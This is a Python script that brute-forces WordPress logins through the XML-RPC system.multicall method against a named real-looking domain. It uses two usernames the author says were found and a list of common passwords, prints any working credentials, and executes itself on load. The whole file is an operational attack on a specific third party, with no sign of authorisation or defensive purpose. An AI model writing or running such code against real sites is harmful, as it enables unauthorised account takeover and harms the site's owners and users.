import xmlrpc.client
import time

def xmlrpc_multicall_attack():
    """Use XML-RPC system.multicall for efficient brute force"""
    
    server = xmlrpc.client.ServerProxy("https://www.tysons.co.ke/properties/xmlrpc.php")
    
    # Usernames we found
    usernames = ['esanya', 'tysonslimited']
    passwords = ['password', 'admin', 'esanya', 'tysons', '123456']
    
    # Build multicall requests
    calls = []
    for user in usernames:
        for pwd in passwords:
            calls.append({
                'methodName': 'wp.getUsersBlogs',
                'params': [user, pwd]
            })
    
    try:
        # Execute all calls at once
        results = server.system.multicall(calls)
        
        for i, result in enumerate(results):
            if isinstance(result, list) and len(result) > 0:
                username = usernames[i // len(passwords)]
                password = passwords[i % len(passwords)]
                print(f"[!] CREDENTIALS FOUND: {username}:{password}")
                return (username, password)
                
        print("[-] No valid credentials found")
        return None
    except Exception as e:
        print(f"[!] XML-RPC error: {e}")
        return None

# Execute attack
xmlrpc_multicall_attack()
